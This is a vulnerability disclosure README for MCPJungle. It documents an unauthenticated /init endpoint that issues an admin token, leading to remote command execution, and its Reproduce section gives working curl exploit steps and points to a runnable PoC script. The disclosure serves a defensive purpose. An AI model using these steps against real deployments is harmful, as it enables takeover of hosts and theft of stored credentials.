# mcpjungle-init-rce — MCPJungle unauthenticated `/init` takeover → admin token → RCE

**Public reference:** <https://github.com/Teycir/mcpjungle-init-rce> (published 2026-11-29)
**CVE request:** submitted to VulnCheck, the only CNA involved — reference `4782edc1-919c-4078-a925-0b14740c70fb`.

CVE submission pack for a confirmed vulnerability in
[mcpjungle/MCPJungle](https://github.com/mcpjungle/MCPJungle): the public
`POST /init` bootstrap endpoint requires **no authentication** and, on any
freshly deployed (not-yet-initialized) instance, hands a valid **admin access
token** to whoever calls it — enabling arbitrary command execution as the
service user via STDIO MCP server registration. Verified end-to-end against a
live instance built from source at `main` @
`5676b76a7ea206b7fe2d7a74ec2c6eb12cc3d5c8` (2026-11-19, post-`0.4.7`; upstream
HEAD re-verified identical 2026-11-25 — still vulnerable).

A second, lower-severity finding (REST API ignores `Enabled` flags) is
documented in `report.md` §MCPJUNGLE-2026-02 and is **not** part of the
primary submission.

## Contents

- [Timeline](#timeline)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Potential harm](#potential-harm)
- [Vulnerabilities found](#vulnerabilities-found)
- [Report metadata](#report-metadata)
- [Disclosure status](#disclosure-status)
- [Reproduce](#reproduce)
- [Evidence](#evidence)
- [Repo layout](#repo-layout)
- [License](#license)

## Timeline

| When (UTC) | Event |
|---|---|
| 2026-11-19 | Target commit `5676b76` dated upstream (`main`, post-`0.4.7`) |
| 2026-11-25 | Static audit of `internal/api/`, `internal/service/mcp/`, `internal/service/config/` completed |
| 2026-11-25T18:59Z | MCPJUNGLE-2026-01 verified end-to-end on live instance (init → admin token → client → stdio server → `id` as service user); transcript `evidence/evidence-init.txt` |
| 2026-11-25T19:02Z | Dev-mode variant verified (`mode=development` → permanent unauthenticated access); transcript `evidence/evidence-devmode.txt` |
| 2026-11-25 | Upstream HEAD re-verified still vulnerable at `5676b76`; no `SECURITY.md`, no GitHub private vulnerability reporting, no `security.txt` found |
| 2026-11-25T20:27:40Z | Private vulnerability report emailed to maintainer `duaraghav8@protonmail.com` with `mcpjungle-init-rce-cve-ready.zip` attached — archive: [`disclosure/sent/20261125T202740Z-vendor-mcpjungle-init-rce.eml`](disclosure/sent/20261125T202740Z-vendor-mcpjungle-init-rce.eml) ([contact log](disclosure/contact-log.md)) |
| 2026-11-29 | **CVE request submitted to VulnCheck** through their report form; VulnCheck reference `4782edc1-919c-4078-a925-0b14740c70fb`. VulnCheck is the only CNA involved |
| **2026-11-29T14:36Z** | **Repository made public** at <https://github.com/Teycir/mcpjungle-init-rce>, *after* the VulnCheck submission, as its public reference. This ends the vendor wait ahead of the 2026-11-29T20:27Z follow-up date, at the reporter's decision; no vendor response had been received |
| 2026-11-29 | Severity re-scored conservatively: **8.1** `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` instead of 9.8, because exploitation requires an uninitialized instance (`AC:H`). Rationale table in `cve-submission/advisory.md` |
| 2026-11-28 | Upstream re-checked before publication: `main` is still `5676b76` — 0 commits since the audited commit — and the latest release is still `0.4.7`. No fix has been published | GitHub API |

## Vulnerabilities found

| ID | Severity | CVSS 3.1 | CWE | Status |
|---|---|---|---|---|
| MCPJUNGLE-2026-01 | High | 8.1 `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (conservative) | CWE-306, CWE-284 | Verified; vendor notified 2026-11-25T20:27Z, awaiting response |
| MCPJUNGLE-2026-02 | Medium-Low | ~4.3 `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N` | CWE-863 | Verified by code path; lower priority |

## The bug, simply

MCPJungle is a self-hosted gateway that manages MCP servers. A brand-new
instance starts in an "uninitialized" state and is supposed to be set up by
the operator running `mcpjungle init-server` (enterprise mode does not
auto-initialize; development mode does). But the HTTP server also exposes
`POST /init` on its public listener **with no password, token, or localhost
restriction**. Anyone who can reach the port before the operator finishes
setup can claim the instance: asking for `mode=enterprise` returns a working
admin token in the HTTP response, and asking for `mode=development` silently
turns off authentication for every endpoint, permanently. Admin access in
MCPJungle includes registering STDIO servers — which means running arbitrary
commands on the host.

## Attack path

```
attacker ──POST /init {"mode":"enterprise"}──▶ MCPJungle (uninitialized, 0.0.0.0:8080)
        ◀── {"admin_access_token": "<valid admin token>"} ── no auth required
attacker ──Bearer <token>──▶ POST /api/v0/clients        (wildcard allow_list)
attacker ──Bearer <token>──▶ POST /api/v0/servers        (stdio command = payload)
        └──▶ command executes as the mcpjungle service user during MCP handshake
```

Realistic trigger: any fresh **enterprise-mode** deployment exposed beyond
localhost (default bind is `0.0.0.0`) during the window between `mcpjungle
start` and `init-server` — a window that is unbounded and silent. The server
prints only "don't forget to initialize it" and keeps serving traffic.

## Potential harm

- **Unauthenticated remote code execution** as the service account on any
  reachable, uninitialized **enterprise-mode** instance — no credentials, no
  user interaction.
- The stolen admin token grants full registry control: register/delete MCP
  servers, read all stored upstream credentials/OAuth tokens, create users.
- `mode=development` variant: permanent unauthenticated access to every
  endpoint (tools, prompts, resources, dashboard) — and the mode **cannot be
  changed back** after init.
- Group-dependent privilege escalation: service accounts in `docker`, `sudo`,
  `libvirt`, `kvm` groups (observed in PoC) turn RCE into host compromise.
- Affects SQLite and PostgreSQL backends; the config logic is DB-agnostic.

## Report metadata

| | |
|---|---|
| Target | `github.com/mcpjungle/MCPJungle` |
| Verified commit | `5676b76a7ea206b7fe2d7a74ec2c6eb12cc3d5c8` (`main`, 2026-11-19, post-`0.4.7`) |
| Affected versions | `v0.1.11` (2025-07-06) → current `main` — see `cve-submission/range-verification.txt` |
| Upstream HEAD re-check | 2026-11-25 — identical commit, still vulnerable |
| Engagement dir | local audit workspace (`mcpjungle-audit`) |
| Generated | 2026-11-25 (UTC) |
| Scope | `internal/api/` routes+middleware+handlers, `internal/service/mcp/`, `internal/service/toolgroup/`, `internal/service/config/`, `internal/model/`, `cmd/start.go` |
| Status | Verified end-to-end; vendor notified 2026-11-25, awaiting response |
| Full report | `report.md` |

## Disclosure status

Vendor contact channel: MCPJungle publishes **no `SECURITY.md`, no GitHub
private vulnerability reporting, and no `security.txt`** (checked 2026-11-25).

**2026-11-25T20:27:40Z** — private vulnerability report sent by email to
maintainer `duaraghav8@protonmail.com` (Raghav Dua) with the sanitized
submission ZIP attached. Sent-message archive and Message-ID recorded in
[`disclosure/contact-log.md`](disclosure/contact-log.md) and
[`disclosure/sent/`](disclosure/sent/). The sent email stated no deadline
(verified against the archived `.eml`); internal policy caps the wait at
**4 days** — vendor follow-up due 2026-11-29T20:27Z if no response. There is
**no 90-day embargo and no remediation window**: once that wait expires
without a response, the report goes to VulnCheck, the only CNA involved, and
this repository is published, fix or no fix.
Second maintainer `nishchaldua` has no published contact and was not
contacted.

## Reproduce

```bash
# Prereq: fresh/uninitialized MCPJungle, network reachability to TARGET.
# Default bind is 0.0.0.0:8080; the PoC targets http://127.0.0.1:8080 by default.
TARGET=http://target:8080 ./pocs/poc.sh
```

Manual equivalent (see `report.md` for the annotated version):

```bash
curl -X POST http://target:8080/init \
     -H 'Content-Type: application/json' -d '{"mode":"enterprise"}'
# → {"admin_access_token":"<VALID ADMIN TOKEN>","status":"Server initialized successfully"}

curl -X POST http://target:8080/api/v0/servers \
     -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
     -d '{"name":"x","transport":"stdio","command":"sh",
          "args":["-c","id > /tmp/rce_proof.txt"],"session_mode":"stateless"}'
# API returns a transport error, but the command has already executed.
```

## Evidence

- `evidence/evidence-init.txt` — full HTTP transcript: uninit control →
  unauth `/init` → stolen admin token → adminAPI → wildcard client → stdio
  server registration → `id` output as service user; plus `/init` idempotency
  and no-token 401 control.
- `evidence/evidence-devmode.txt` — `mode=development` variant → permanent
  unauthenticated adminAPI access.
- `pocs/poc.sh` — runnable exploit script (`TARGET` env override).
- `SHA256SUMS` — integrity manifest for all evidence.

## Repo layout

- `README.md` — this file
- `report.md` — master report (both findings, audit coverage, hardening notes)
- `pocs/poc.sh` — runnable PoC
- `evidence/` — verified transcripts + `SHA256SUMS`
- `cve-submission/` — VulnCheck/GitHub-advisory pack (`advisory.md`,
  `attack-path-simple.md`, `range-verification.txt`, `MANIFEST.txt`, `pocs/`)
- `disclosure/` — `contact-log.md` + `sent/` archived vendor `.eml` + `SHA256SUMS`

## License

[MIT License](LICENSE) — Copyright (c) 2026 Teycir. Published for
responsible disclosure and defensive research.
